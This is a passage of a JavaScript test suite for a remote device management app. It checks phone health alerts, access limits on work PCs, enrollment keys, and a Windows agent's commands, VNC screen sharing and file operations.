    const pc = app(K, 'pcpc0000145', 'Shop Desktop', 'windows', { 'X-Beam-App-Version': '1.37.0', ...from('100.64.45.2') });
    for (const h of [pc, phone]) assert.equal((await s.req('GET', '/api/me', { headers: h })).status, 200);
    assert.ok((await s.req('GET', '/api/info', { headers: pc })).json.features.includes('phone-health'), 'the feature');
    const H = 3600e3, M = 60e3;
    const t0 = Date.now() - 3 * H;
    const base = (at, extra = {}, battery = {}) => ({
      at, battery: { level: 50, charging: false, plug: '', tempC: 31.5, voltageMv: 4000, currentMa: -500, health: 'good', cycles: 120, fullMah: 4800, ...battery },
      thermal: 'none', headroom: 0.3, saver: false, idle: false, screen: true, memory: { avail: 4e9, total: 16e9 },
      android: { release: '16', sdk: 36, patch: new Date(Date.now() - 20 * 86400e3).toISOString().slice(0, 10) },
      net: { type: 'wifi', metered: false, downKbps: 300000, wifi: { rssi: -60, linkMbps: 720, freqMhz: 5745, std: 'ax' } },
      data: { rx: 1e9, tx: 2e8, mobileRx: 0, mobileTx: 0 }, usage: 'on', apps: [{ name: 'Secret Chat App', fgMin: 42, rx: 5e7, tx: 1e6 }], futureKey: 1, ...extra,
    });
    const put = body => s.req('PUT', '/api/devices/me/status', { headers: json(phone), body: JSON.stringify({ phone: body }) }).then(r => r.status);
    const phoneAlerts = async () => (await s.req('GET', '/api/alerts', { headers: pc })).json.alerts.filter(a => a.kind === 'phone');
    const health = async () => (await s.req('GET', '/api/devices/phone000145/phone', { headers: pc })).json;

    // 1. Checked: bad shapes refused (a 400 names what)
    for (const bad of [{ battery: { level: 101, charging: false } }, { battery: { level: 50, charging: 'yes' } }, { thermal: 'warm' }, { net: { type: 'lte' } },
      { apps: Array.from({ length: 13 }, (_, i) => ({ name: `a${i}`, fgMin: 1 })) }, { apps: [{ name: '', fgMin: 1 }] }, { android: { release: '16', patch: 'Nov 2026' } },
      { memory: { avail: 9, total: 8 } }, { net: { type: 'wifi', wifi: { rssi: 5 } } }, 'warm']) {
      const r = await s.req('PUT', '/api/devices/me/status', { headers: json(phone), body: JSON.stringify({ phone: typeof bad === 'string' ? bad : { at: t0, ...bad } }) });
      assert.equal(r.status, 400, JSON.stringify(bad));
      assert.match(r.json.error, /^phone: /);
    }
    // 2. A report: every device sees it, newer keys left out; Device info's facts untouched
    assert.equal(await put(base(t0)), 204);
    const dev = (await s.req('GET', '/api/devices', { headers: pc })).json.devices.find(d => d.id === 'phone000145');
    assert.equal(dev.status.phone.battery.tempC, 31.5);
    assert.equal(dev.status.phone.net.wifi.freqMhz, 5745);
    assert.equal(dev.status.phone.futureKey, undefined, 'a key it doesn’t know is left out');
    assert.deepEqual(dev.status.phone.apps, [{ name: 'Secret Chat App', fgMin: 42, rx: 5e7, tx: 1e6 }]);
    let h = await health();
    assert.equal(h.samples.length, 1);
    assert.deepEqual(h.samples[0], { at: t0, l: 50, c: 0, t: 31.5, p: -2, s: 1, w: -60, h: 0 }, 'a sample: level, charging, °C, W, screen, Wi-Fi, heat');
    assert.deepEqual(h.findings, [], 'nothing worth a look');
    // 3. Plugged in on a weak pad: 20 minutes and the level not up → "Plugged in but not charging" (a problem: one alert)
    for (const [i, level] of [[0, 30], [1, 30], [2, 29]]) assert.equal(await put(base(t0 + (30 + i * 11) * M, {}, { level, charging: true, plug: 'wireless', currentMa: -50 })), 204);
    h = await health();
    const charger = h.findings.find(f => f.id === 'charger');
    assert.ok(charger && charger.level === 'bad', `the charger finding: ${JSON.stringify(h.findings)}`);
    assert.equal(charger.summary, '30% → 29% over 22 minutes: a weak charger, a worn cable, or the phone not seated on its pad.');
    let list = await phoneAlerts();
    assert.equal(list.length, 1, 'one alert');
    assert.equal(list[0].text, 'Robin Phone: Plugged in but not charging (30% → 29% over 22 minutes: a weak charger, a worn cable, or the phone not seated on its pad.)');
    assert.deepEqual((await s.req('GET', '/api/inbox', { headers: pc })).json.alerts.map(a => a.title).slice(0, 1), ['Phone'], 'in the inbox as “Phone”');
    assert.equal(await put(base(t0 + 64 * M, {}, { level: 29, charging: true, plug: 'wireless', currentMa: -40 })), 204);
    assert.equal((await phoneAlerts()).length, 1, 'still the same problem: no new alert');
    // 4. Hot, and unplugged: the hot battery alerts (alone: the charger's is gone)
    assert.equal(await put(base(t0 + 70 * M, {}, { level: 29, tempC: 46.2 })), 204);
    list = await phoneAlerts();
    assert.equal(list.length, 2);
    assert.match(list[0].text, /^Robin Phone: The battery is hot: 46\.2 °C \(115 °F\)/);
    // 5. Screen off for an hour and more, going down 6 %/h; weak Wi-Fi; an old security patch: warnings (no alert)
    const old = new Date(Date.now() - 200 * 86400e3).toISOString().slice(0, 10);
    for (const [i, level] of [[0, 80], [1, 77], [2, 74], [3, 72]]) {
      assert.equal(await put(base(t0 + (80 + i * 25) * M, { screen: false, net: { type: 'wifi', wifi: { rssi: -80, linkMbps: 6, freqMhz: 2437 } }, android: { release: '16', patch: old } }, { level })), 204);
    }
    h = await health();
    const ids = h.findings.map(f => `${f.id}:${f.level}`);
    assert.deepEqual(ids.sort(), ['drain:warn', 'patch:warn', 'wifi:warn'], `warnings only: ${ids}`);
    assert.match(h.findings.find(f => f.id === 'drain').title, /^Using 6\.4% an hour with the screen off$/);
    assert.equal((await phoneAlerts()).length, 2, 'warnings don’t alert');
    assert.equal(h.samples.length, 10, 'a sample a report');
    // 6. The switch for devices' health: off, only the log
    let r = await s.req('PATCH', '/api/settings', { headers: json(pc), body: JSON.stringify({ alerts: { health: false } }) });
    assert.equal(r.status, 200);
    assert.equal(await put(base(t0 + 180 * M, { thermal: 'critical' })), 204);
    assert.equal((await phoneAlerts()).length, 2, 'switched off: no alert');
    assert.ok(await waitFor(() => /Robin Phone: Android is slowing the phone down to cool it \(critical\)/.test(s.out), 5000).then(() => true, () => false), 'logged');
    await s.req('PATCH', '/api/settings', { headers: json(pc), body: JSON.stringify({ alerts: { health: true } }) });
    // 7. 48 hours kept: an older report isn't a sample
    assert.equal(await put(base(Date.now() - 49 * H)), 204);
    assert.ok((await health()).samples.every(x => x.at > Date.now() - 48 * H - M), 'nothing older than 48 hours');
    // 8. Never an app's name in the log (the first report's line says "phone health")
    assert.doesNotMatch(s.out, /Secret Chat App/);
    assert.match(s.out, /Robin Phone reports its status: .*phone health \(battery 31\.5 °C\)/);
  } finally {
    await s.stop();
  }
});

test('1.46 work PCs: a tag:work machine or a work sign-in sees only itself (devices, items, events, info), uses only its own routes (403 work), never controls and is never trusted; files go to it alone and come back only to a device that asked; the enrollment key; making a PC a work PC and back; no automatic sign-in from its machine', async () => {
  const IP = { laptop: '100.64.92.20', work: '100.64.92.30', work2: '100.64.92.31', acc: '100.64.92.40' };
  const ts = await fakeTailscale({
    self: ['100.64.92.100'],
    peers: [
      { name: 'robin-laptop', ips: [IP.laptop], user: 'robin@example.com' },
      { name: 'security-desktop', ips: [IP.work], user: 'tagged-devices', info: { Tags: ['tag:work'] } },
      { name: 'front-desk', ips: [IP.work2], user: 'tagged-devices', info: { Tags: ['tag:work'] } },
      { name: 'accesscontrol-laptop', ips: [IP.acc], user: 'robin@example.com' },
    ],
    whois: {
      [IP.laptop]: { login: 'robin@example.com', node: 'robin-laptop', ips: [IP.laptop] },
      [IP.acc]: { login: 'robin@example.com', node: 'accesscontrol-laptop', ips: [IP.acc] },
    },
  });
  const s = await startServer('work-pcs', 8791, { env: { BEAM_TAILSCALE: '', BEAM_TAILSCALE_SOCKET: ts.socket, BEAM_TAILSCALE_OWNERS: 'robin@example.com' } });
  const K = s.key;
  const devKey = () => crypto.randomBytes(32).toString('base64url');
  const say = (h, text, to) => post(s, '/api/text', { text, ...(to && { to }) }, h);
  try {
    const own = app(K, 'ownlaptop01', 'Robin Laptop', 'windows', from(IP.laptop));
    assert.equal((await s.req('GET', '/api/me', { headers: own })).status, 200);
    const ownEv = await openEvents(s.port, own);
    await ownEv.wait('hello');
    // 1. A work pairing link (only a trusted sign-in makes one) signs the security desktop in as a work PC.
    const link = (await s.req('GET', '/api/pair?work=1', { headers: own })).json.key;
    const w = app(link, 'workpc00001', 'Security Desktop', 'windows', { ...from(IP.work), 'X-Beam-Device-Key': devKey(), 'X-Beam-Profile': 'e5e5e5e5e5e5e5e5', 'X-Beam-App-Version': '1.38.0' });
    let r = await s.req('GET', '/api/me', { headers: w });
    assert.equal(r.status, 200, r.body);
    assert.equal(r.json.auth.trusted, false, 'never trusted');
    assert.equal(r.json.work, true);
    const ownList = async () => (await s.req('GET', '/api/devices', { headers: own })).json.devices;
    assert.equal((await ownList()).find(d => d.id === 'workpc00001').work, true, 'the owner sees a work PC');
    assert.equal((await ownList()).find(d => d.id === 'ownlaptop01').work, undefined);
    r = await s.req('GET', '/api/devices', { headers: w });
    assert.deepEqual(r.json.devices.map(d => d.id), ['workpc00001'], 'it sees only itself');
    r = await s.req('GET', '/api/info', { headers: w });
    assert.equal(r.json.work, true);
    for (const k of ['tailscaleOwners', 'storage', 'passwordSet', 'family', 'tailscaleSignIn']) assert.ok(!(k in r.json), k);
    assert.ok(r.json.features.includes('work-pcs'));
    // 2. Only its own routes.
    for (const [m, route, body] of [['GET', '/api/alerts'], ['GET', '/api/sites'], ['GET', '/api/settings'], ['GET', '/api/logs'], ['GET', '/api/inbox'],
      ['GET', '/api/login-requests'], ['GET', '/api/pair'], ['GET', '/api/work'], ['POST', '/api/rc/sessions', { device: 'ownlaptop01' }],
      ['POST', '/api/devices/ownlaptop01/commands', { shell: 'cmd', command: 'dir' }], ['PUT', '/api/read', { conversation: 'all', ts: 1 }],
      ['PUT', '/api/devices/workpc00001/trust', { trusted: true }], ['POST', '/api/devices/ownlaptop01/ring', {}], ['GET', '/api/devices/ownlaptop01/history'],
      ['GET', '/api/devices/ownlaptop01/backups'], ['PUT', '/api/devices/ownlaptop01/settings', { phoneNotifications: false }], ['GET', '/api/connections']]) {
      r = await s.req(m, route, { headers: json(w), ...(body && { body: JSON.stringify(body) }) });
      assert.equal(r.status, 403, `${m} ${route}: ${r.body}`);
      assert.equal(r.json.reason, 'work', route);
    }
    // 3. Items: "every device" never reaches it; a file or text for it alone does; it's sent to on its own.
    const wEv = await openEvents(s.port, w);
    await wEv.wait('hello');
    r = await say(own, 'for my own devices');
    assert.equal(r.status, 201);
    const forAll = r.json.id;
    r = await say(own, 'for the security desktop', ['workpc00001']);
    assert.equal(r.status, 201, r.body);
    const forWork = r.json.id;
    r = await say(own, 'two at once', ['workpc00001', 'ownlaptop01']);
    assert.equal(r.status, 400);
    assert.equal(r.json.reason, 'work');
    await wEv.wait('item', d => d.id === forWork);
    await ownEv.wait('item', d => d.id === forAll);
    await sleep(300);
    assert.ok(!wEv.events.some(e => e.event === 'item' && e.data.id === forAll), 'no item for every device');
    r = await s.req('GET', '/api/items', { headers: w });
    assert.deepEqual(r.json.items.map(i => i.id), [forWork]);
    assert.equal((await s.req('GET', `/api/items/${forAll}`, { headers: w })).status, 404);
    assert.equal((await s.req('GET', `/api/items/${forWork}`, { headers: w })).status, 200);
    assert.equal((await s.req('GET', `/api/items?since=${encodeURIComponent(r.json.cursor)}`, { headers: w })).json.delta, false);
    // The devices event: only itself.
    await s.req('PUT', '/api/devices/me/status', { headers: json(own), body: JSON.stringify({ battery: 50 }) });
    const devEv = await wEv.wait('devices');
    assert.deepEqual(devEv.data.devices.map(d => d.id), ['workpc00001']);
    // It sends back only to a device that asked (a session's viewer, a copy, a collect).
    r = await say(w, 'hello from the security desk', ['ownlaptop01']);
    assert.equal(r.status, 403);
    assert.equal(r.json.reason, 'work');
    r = await say(w, 'to everyone');
    assert.equal(r.status, 403, 'nor to every device');
    // 4. It never controls (the viewer's check) and nothing changes trust.
    assert.ok(!wEv.events.some(e => /^(login-request|alert|inbox|settings|sites)/.test(e.event)), 'none of the owner’s events');
    // 6. Its machine: no automatic sign-in, no master key, any other sign-in there a work one too.
    r = await s.req('POST', '/api/autopair', { headers: json(viaServe(IP.work, 'robin@example.com')), body: '{}' });
    assert.equal(r.status, 403);
    assert.equal(r.json.reason, 'work');
    r = await s.req('GET', '/api/devices', { headers: app(K, 'webonwork01', 'Edge on security-desktop', 'web', from(IP.work)) });
    assert.equal(r.status, 403, 'the master key from a work machine');
    // 7. The enrollment key: reusable up to its count, only from a tag:work machine, a work sign-in each time.
    r = await s.req('POST', '/api/work/enroll', { headers: json(own), body: JSON.stringify({ max: 1, days: 2 }) });
    assert.equal(r.status, 201, r.body);
    const enroll = r.json.key;
    assert.match(enroll, /^be_/);
    assert.equal((await s.req('POST', '/api/work/enroll', { headers: json(w), body: '{}' })).status, 403, 'not from a work PC');
    const login = (ip, id) => s.req('POST', '/api/login', { headers: json({ ...from(ip), 'X-Beam-Device-Id': id, 'X-Beam-Platform': 'windows' }), body: JSON.stringify({ secret: enroll, client: 'app' }) });
    r = await login(IP.laptop, 'notwork0001');
    assert.equal(r.status, 403, 'not from an untagged machine');
    assert.match(r.json.error, /tag:work/);
    r = await login(IP.work2, 'frontdesk01');
    assert.equal(r.status, 200, r.body);
    const fd = app(r.json.key, 'frontdesk01', 'Front Desk', 'windows', from(IP.work2));
    r = await s.req('GET', '/api/me', { headers: fd });
    assert.equal(r.json.auth.trusted, false);
    assert.ok(r.json.work);
    assert.equal((await ownList()).find(d => d.id === 'frontdesk01').work, true);
    assert.equal((await login(IP.work2, 'frontdesk02')).status, 403, 'used up');
    const keys = (await s.req('GET', '/api/work', { headers: own })).json;
    assert.equal(keys.tag, 'tag:work');
    assert.deepEqual(keys.enroll.map(e => [e.used, e.max]), [[1, 1]]);
    assert.ok(!JSON.stringify(keys).includes(enroll.slice(3, 15)), 'never the key itself');
    assert.equal((await s.req('DELETE', `/api/work/enroll/${keys.enroll[0].id}`, { headers: own })).status, 204);
    // 8. A sign-in request from a work machine is approved as a work PC.
    r = await s.req('POST', '/api/login-requests', { headers: json(from(IP.work2)), body: JSON.stringify({ name: 'Front Desk 2', platform: 'windows' }) });
    assert.equal(r.status, 201, r.body);
    const reqCode = r.json.code;
    const listed = (await s.req('GET', '/api/login-requests', { headers: own })).json.requests.find(x => x.code === reqCode);
    assert.equal(listed.work, true);
    // 9. Making a PC of the user's a work PC (the access control laptop) and back.
    const accLink = (await s.req('GET', '/api/pair', { headers: own })).json.key;
    const acc = app(accLink, 'accessctl01', 'Access Control', 'windows', from(IP.acc));
    r = await s.req('GET', '/api/me', { headers: acc });
    assert.equal(r.json.auth.trusted, true);
    assert.equal((await s.req('GET', '/api/alerts', { headers: acc })).status, 200);
    assert.equal((await s.req('PUT', '/api/devices/accessctl01/work', { headers: json(acc), body: JSON.stringify({ work: true }) })).status, 400, 'not itself');
    assert.equal((await s.req('PUT', '/api/devices/accessctl01/work', { headers: json(fd), body: JSON.stringify({ work: true }) })).status, 403);
    r = await s.req('PUT', '/api/devices/accessctl01/work', { headers: json(own), body: JSON.stringify({ work: true }) });
    assert.equal(r.status, 200, r.body);
    r = await s.req('GET', '/api/alerts', { headers: acc });
    assert.equal(r.status, 403);
    assert.equal((await s.req('GET', '/api/me', { headers: acc })).json.auth.trusted, false);
    r = await s.req('POST', '/api/autopair', { headers: json(viaServe(IP.acc, 'robin@example.com')), body: '{}' });
    assert.equal(r.json.reason, 'work', 'its machine is a work one now: ' + r.body);
    r = await s.req('PUT', '/api/devices/workpc00001/work', { headers: json(own), body: JSON.stringify({ work: false }) });
    assert.equal(r.status, 409, 'a tag:work machine stays a work PC');
    r = await s.req('PUT', '/api/devices/accessctl01/work', { headers: json(own), body: JSON.stringify({ work: false }) });
    assert.equal(r.status, 200);
    assert.equal((await s.req('GET', '/api/alerts', { headers: acc })).status, 200, 'one of yours again');
    assert.equal((await s.req('GET', '/api/me', { headers: acc })).json.auth.trusted, false, 'trust comes back only when approved again');
    // 10. The log: who became what; never a key.
    assert.match(s.out, /Security Desktop is a work PC now/);
    assert.match(s.out, /Access Control is one of your devices again/);
    assert.match(s.out, /as a work PC with the work enrollment key/);
    assert.ok(!s.out.includes(enroll) && !s.out.includes(link));
    ownEv.close();
    wEv.close();
  } finally {
    await s.stop();
    await ts.close();
  }
});

test('1.46 the work agent (BeamWork.exe, console + test mode): installs with an enrollment key, signs in as a work PC (platform work, its device key), reports its status, takes a command as SYSTEM and says why not as the user, sends its log, hears restart/lock (test mode: only logged), is offered its updates; power only to a work agent, from a trusted sign-in', async () => {
  const exe = path.join(ROOT, 'work-agent', 'bin', 'BeamWork.exe');
  if (!IS_WIN || !fs.existsSync(exe)) return console.log('    (skipped: BeamWork.exe isn’t built: work-agent\\build.cmd)');
  const LAP = '100.64.93.20';
  const ts = await fakeTailscale({
    self: ['100.64.93.100'],
    peers: [{ name: 'robin-laptop', ips: [LAP], user: 'robin@example.com' }],
    whois: { [LAP]: { login: 'robin@example.com', node: 'robin-laptop', ips: [LAP] } },
  });
  const s = await startServer('work-agent', 8792, { env: { BEAM_TAILSCALE: '', BEAM_TAILSCALE_SOCKET: ts.socket, BEAM_TAILSCALE_OWNERS: 'robin@example.com' } });
  const data = path.join(TMP, 'work-agent-data');
  const env = { ...process.env, BEAMWORK_DATA: data, BEAMWORK_TEST: '1' };
  let agent = null;
  try {
    const own = app(s.key, 'ownlaptop01', 'Robin Laptop', 'windows', { ...from(LAP), 'X-Beam-Profile': 'b2b2b2b2b2b2b2b2', 'X-Beam-App-Version': '1.38.0' });
    await s.req('GET', '/api/me', { headers: own });
    // Its key: for any machine (the agent asks from this server's own PC, which no tag marks)
    const key = (await post(s, '/api/work/enroll', { max: 1, anyMachine: true }, own)).json.key;
    const install = spawnSync(exe, ['install', '--server', `http://127.0.0.1:${s.port}`, '--key', key, '--name', 'Security Desktop'], { env, encoding: 'utf8' });
    assert.equal(install.status, 0, install.stdout + install.stderr);
    const cfg = JSON.parse(fs.readFileSync(path.join(data, 'config.json'), 'utf8'));
    assert.ok(cfg.deviceId.startsWith('work-') && cfg.enrollKey && !JSON.stringify(cfg).includes(key), 'the key kept sealed');
    agent = spawn(exe, ['console'], { env, stdio: ['ignore', 'pipe', 'pipe'] });
    let out = '';
    agent.stdout.on('data', d => { out += d; });
    agent.stderr.on('data', d => { out += d; });
    const list = async () => (await s.req('GET', '/api/devices', { headers: own })).json.devices;
    const pc = await waitFor(async () => (await list()).find(d => d.name === 'Security Desktop' && d.status?.os), 20000).catch(() => null);
    assert.ok(pc, `it reports its status: ${out}`);
    assert.equal(pc.platform, 'work');
    assert.equal(pc.work, true);
    assert.match(pc.status.os, /^Windows/);
    assert.equal(pc.status.commands, true);
    assert.ok(pc.status.bootedAt > Date.UTC(2020, 0, 1));
    assert.ok(!JSON.parse(fs.readFileSync(path.join(data, 'config.json'), 'utf8')).enrollKey, 'the key is forgotten once used');
    await waitFor(async () => (await list()).find(d => d.id === pc.id).can.commands, 10000);
    // A command as SYSTEM (here: the test's own account) and one as the user at the screen (refused here: not SYSTEM).
    let c = await openCommand(s.port, own, `/api/devices/${pc.id}/commands`, { shell: 'cmd', command: 'echo hello from the agent' });
    assert.equal(c.status, 200, JSON.stringify(c.json));
    let end = await c.wait('end', () => true, 20000);
    assert.equal(end.data.code, 0, `${JSON.stringify(c.events)} agent: ${out}`);
    assert.match(c.events.filter(e => e.event === 'out').map(e => JSON.stringify(e.data)).join(''), /hello from the agent/);
    c = await openCommand(s.port, own, `/api/devices/${pc.id}/commands`, { shell: 'powershell', command: 'Write-Output (2+3)' });
    end = await c.wait('end', () => true, 30000);
    assert.equal(end.data.code, 0, JSON.stringify(c.events));
    assert.match(c.events.filter(e => e.event === 'out').map(e => JSON.stringify(e.data)).join(''), /5/);
    c = await openCommand(s.port, own, `/api/devices/${pc.id}/commands`, { shell: 'cmd', command: 'whoami', as: 'user' });
    end = await c.wait('end', () => true, 20000);
    assert.notEqual(end.data.code, 0);
    assert.match(c.events.filter(e => e.event === 'out').map(e => JSON.stringify(e.data)).join(''), /Couldn.t start it/);
    // Its log from anywhere.
    let r = await post(s, `/api/devices/${pc.id}/log`, {}, own);
    assert.equal(r.status, 200, r.body);
    assert.match(r.json.text, /Signed in to Beam as a work PC/);
    assert.doesNotMatch(r.json.text, /hello from the agent|Write-Output/, 'never a command or its output');
    // Power: to a work agent only, from a trusted sign-in; test mode logs it.
    r = await post(s, `/api/devices/${pc.id}/power`, { action: 'restart', delay: 120, message: 'Updates tonight' }, own);
    assert.equal(r.status, 202, r.body);
    r = await post(s, `/api/devices/${pc.id}/power`, { action: 'lock' }, own);
    assert.equal(r.status, 202);
    assert.equal((await post(s, `/api/devices/${pc.id}/power`, { action: 'explode' }, own)).status, 400);
    assert.equal((await post(s, '/api/devices/ownlaptop01/power', { action: 'restart' }, own)).status, 409, 'not a work agent');
    await waitFor(() => /Power: restart in 120 s/.test(out) && /Power: lock/.test(out), 10000).catch(() => {});
    assert.match(out, /Power: restart in 120 s, asked from Robin Laptop/);
    assert.match(out, /test mode, nothing done/);
    assert.match(s.out, /Robin Laptop asked Security Desktop to restart in 120 s/);
    // Its screen through Beam's VNC relay: the helper answers RFB 3.8 and sends a Tight JPEG of the screen (read only:
    // test mode plays no input; nothing is kept).
    await waitFor(async () => (await list()).find(d => d.id === pc.id).can.remoteControl, 10000);
    r = await post(s, '/api/rc/sessions', { device: pc.id }, own);
    assert.equal(r.status, 409, 'a work PC shares its screen through VNC');
    assert.equal(r.json.reason, 'vnc');
    r = await post(s, '/api/rc/sessions', { device: pc.id, kind: 'vnc' }, own);
    assert.equal(r.status, 201, r.body);
    const v = await wsOpen(s.port, `/api/rc/sessions/${r.json.id}/vnc`, own);
    assert.equal(v.status, 101, JSON.stringify(v));
    let at = 0;
    const agentLog = () => { try { return fs.readFileSync(path.join(data, 'logs', 'agent.log'), 'utf8').split(/\r?\n/).filter(l => /Screen/.test(l)).join(' | '); } catch { return ''; } };
    const take = async n => { await waitFor(() => v.data.length >= at + n, 20000).catch(() => { throw new Error(`no RFB data; agent.log: ${agentLog()}`); }); const b = v.data.subarray(at, at + n); at += n; return b; };
    assert.equal((await take(12)).toString(), 'RFB 003.008\n');
    v.send(Buffer.from('RFB 003.008\n'));
    assert.deepEqual([...(await take(2))], [1, 1], 'security: None (Beam is the security)');
    v.send(Buffer.from([1]));
    assert.equal((await take(4)).readUInt32BE(0), 0);
    v.send(Buffer.from([1]));
    const init = await take(24);
    const w = init.readUInt16BE(0), h = init.readUInt16BE(2);
    assert.ok(w > 0 && h > 0, `${w}x${h}`);
    await take(init.readUInt32BE(20));
    const enc = Buffer.alloc(8);
    enc[0] = 2;
    enc.writeUInt16BE(1, 2);
    enc.writeInt32BE(7, 4);
    v.send(enc);
    const ask = Buffer.alloc(10);
    ask[0] = 3;
    ask.writeUInt16BE(w, 6);
    ask.writeUInt16BE(h, 8);
    v.send(ask);
    const head = await take(4);
    assert.equal(head[0], 0, 'FramebufferUpdate');
    assert.ok(head.readUInt16BE(2) >= 1);
    const rect = await take(12);
    assert.deepEqual([rect.readUInt16BE(4), rect.readUInt16BE(6)], [w, h], 'the whole screen first');
    assert.equal(rect.readInt32BE(8), 7, 'Tight');
    assert.equal((await take(1))[0], 0x90, 'JPEG');
    let b = (await take(1))[0], len = b & 0x7f;
    if (b & 0x80) { b = (await take(1))[0]; len |= (b & 0x7f) << 7; if (b & 0x80) len |= (await take(1))[0] << 14; }
    const jpg = await take(len);
    assert.deepEqual([jpg[0], jpg[1]], [0xff, 0xd8], 'a JPEG');
    // (1.48, the agent 1.2: less lag) The pointer's shape for the viewer to draw (Cursor), frames as they come
    // (Continuous Updates) paced by fences, the viewer's quality level (9: the whole screen again).
    const msg = async () => {
      const t = (await take(1))[0];
      if (t === 150) return { t };
      if (t === 248) { const f = await take(8); return { t, flags: f.readUInt32BE(3), payload: await take(f[7]) }; }
      assert.equal(t, 0, `a message the viewer knows (${t})`);
      const n = (await take(3)).readUInt16BE(1);
      const rects = [];
      for (let i = 0; i < n; i++) {
        const x = await take(12);
        const rc = { x: x.readUInt16BE(0), y: x.readUInt16BE(2), w: x.readUInt16BE(4), h: x.readUInt16BE(6), e: x.readInt32BE(8) };
        if (rc.e === -239) { rc.pixels = await take(rc.w * rc.h * 4); rc.mask = await take(Math.ceil(rc.w / 8) * rc.h); }
        else if (rc.e === 7) {
          assert.equal((await take(1))[0], 0x90);
          let c = (await take(1))[0], n2 = c & 0x7f;
          if (c & 0x80) { c = (await take(1))[0]; n2 |= (c & 0x7f) << 7; if (c & 0x80) n2 |= (await take(1))[0] << 14; }
          await take(n2);
        } else if (rc.e !== -223) assert.fail(`encoding ${rc.e}`);
        rects.push(rc);
      }
      return { t, rects };
    };
    const encs = [7, -239, -313, -312, -23];
    const enc2 = Buffer.alloc(4 + 4 * encs.length);
    enc2[0] = 2;
    enc2.writeUInt16BE(encs.length, 2);
    encs.forEach((e, i) => enc2.writeInt32BE(e, 4 + i * 4));
    v.send(enc2);
    assert.equal((await msg()).t, 150, 'continuous updates can be had (EndOfContinuousUpdates)');
    const cu = Buffer.alloc(10);
    cu[0] = 150;
    cu[1] = 1;
    cu.writeUInt16BE(w, 6);
    cu.writeUInt16BE(h, 8);
    v.send(cu);
    let m = await msg();
    assert.equal(m.t, 0, 'a frame without asking');
    const cur = m.rects.find(x => x.e === -239);
    assert.ok(cur, 'the pointer shape');
    // (a session where Windows draws no pointer, its display asleep say: an empty one, the viewer shows its dot)
    if (cur.w > 0) {
      assert.ok(cur.h > 0 && cur.x < cur.w && cur.y < cur.h, `its hotspot inside it: ${JSON.stringify({ x: cur.x, y: cur.y, w: cur.w, h: cur.h })}`);
      assert.ok(cur.mask.some(b => b), 'some of it shows');
    } else assert.equal(cur.h, 0);
    assert.ok(m.rects.some(x => x.e === 7 && x.w === w && x.h === h), 'the whole screen again, at the new quality');
    const fence = await msg();
    assert.deepEqual([fence.t, fence.flags, fence.payload.readUInt32BE(0)], [248, 0x80000000, 1], 'a fence after the frame');
    const ans = Buffer.alloc(13);
    ans[0] = 248;
    ans[8] = 4;
    ans.writeUInt32BE(1, 9);
    v.send(ans);
    v.send(Buffer.from([248, 0, 0, 0, 0x80, 0, 0, 3, 2, 0xab, 0xcd]));
    let reply = null;
    for (let i = 0; i < 40 && !reply; i++) {
      m = await msg();
      if (m.t === 248 && !(m.flags & 0x80000000)) reply = m;
      else if (m.t === 248) { const a2 = Buffer.alloc(13); a2[0] = 248; a2[8] = 4; m.payload.copy(a2, 9); v.send(a2); } // (a frame the screen changed for: answered)
    }
    assert.ok(reply, 'its own fence answered');
    assert.deepEqual([reply.flags, [...reply.payload]], [3, [0xab, 0xcd]]);
    v.close();
    await waitFor(() => /Screen: .*session ended/.test(out), 15000).catch(() => {});
    assert.match(out, /Screen: Robin Laptop is controlling this PC/);
    // (1.49, the agent 1.3) its health: memory, the drives, the findings (as this user, not SYSTEM: some parts left out).
    const hl = (await list()).find(d => d.id === pc.id).status.health;
    assert.ok(hl && hl.memory?.total > 0 && hl.drives?.length > 0 && Array.isArray(hl.checks), JSON.stringify(hl));
    // (1.48, the agent 1.2) its hostname in its status; Windows' restarts and sign-ins sent for its history.
    assert.equal(String((await list()).find(d => d.id === pc.id).status.hostname).toLowerCase(), os.hostname().toLowerCase());
    await waitFor(() => /History: (sent \d+ new record|nothing new)/.test(out), 15000).catch(() => {});
    assert.match(out, /History: (sent \d+ new record|nothing new)/);
    assert.doesNotMatch(out, /History: not sent/);
    // (1.47) Its files: the drives as roots, a scratch folder listed, previewed, searched, written to and copied from.
    const scratch = path.join(TMP, 'work-files');
    fs.mkdirSync(path.join(scratch, 'sub'), { recursive: true });
    fs.writeFileSync(path.join(scratch, 'a.txt'), 'hello from the work PC');
    fs.writeFileSync(path.join(scratch, 'sub', 'b.log'), 'deep');
    const drive = path.resolve(scratch).slice(0, 1).toUpperCase();
    const share = drive.charCodeAt(0).toString(16).padStart(8, '0');
    const rel = path.resolve(scratch).slice(3).split(path.sep).join('/');
    const files = (route, body) => post(s, `/api/devices/${pc.id}/files${route}`, body, own);
    await waitFor(async () => (await list()).find(d => d.id === pc.id).can.write, 10000);
    r = await files('', {});
    assert.equal(r.status, 200, r.body);
    assert.ok(r.json.shares.some(x => x.id === share && x.name.endsWith(`(${drive}:)`)), JSON.stringify(r.json));
    r = await files('', { share, path: rel });
    assert.equal(r.status, 200, r.body);
    assert.deepEqual(r.json.entries.map(e => [e.n, Boolean(e.dir)]), [['sub', true], ['a.txt', false]]);
    r = await files('/preview', { share, path: rel, name: 'a.txt' });
    assert.equal(r.status, 200, r.body);
    assert.equal(r.body, 'hello from the work PC');
    assert.equal(r.headers['x-beam-preview'], 'text');
    r = await files('/search', { share, path: rel, q: 'b.log' });
    assert.deepEqual(r.json.results.map(e => [e.p, e.n]), [['sub', 'b.log']]);
    assert.equal((await files('/mkdir', { share, path: rel, name: 'New folder' })).status, 200);
    assert.equal((await files('/new', { share, path: rel, name: 'notes.txt' })).status, 200);
    assert.equal((await files('/new', { share, path: rel, name: 'notes.txt' })).status, 409, 'not over one');
    assert.equal((await files('/mkdir', { share, path: rel, name: 'a/b' })).status, 400);
    assert.equal((await files('/rename', { share, path: rel, name: 'notes.txt', to: 'notes2.txt' })).status, 200);
    assert.ok(fs.statSync(path.join(scratch, 'New folder')).isDirectory() && fs.existsSync(path.join(scratch, 'notes2.txt')) && !fs.existsSync(path.join(scratch, 'notes.txt')));
    r = await s.req('PUT', `/api/file?name=put.txt&to=${pc.id}`, { headers: own, body: 'put on the PC' });
    assert.equal(r.status, 201, r.body);
    r = await files('/put', { share, path: rel, items: [r.json.id] });
    assert.equal(r.status, 200, r.body);
    assert.equal(r.json.saved, 1);
    assert.equal(fs.readFileSync(path.join(scratch, 'put.txt'), 'utf8'), 'put on the PC');
    r = await files('/copy', { share, path: rel, names: ['a.txt'] });
    assert.equal(r.json.sending, 1, r.body);
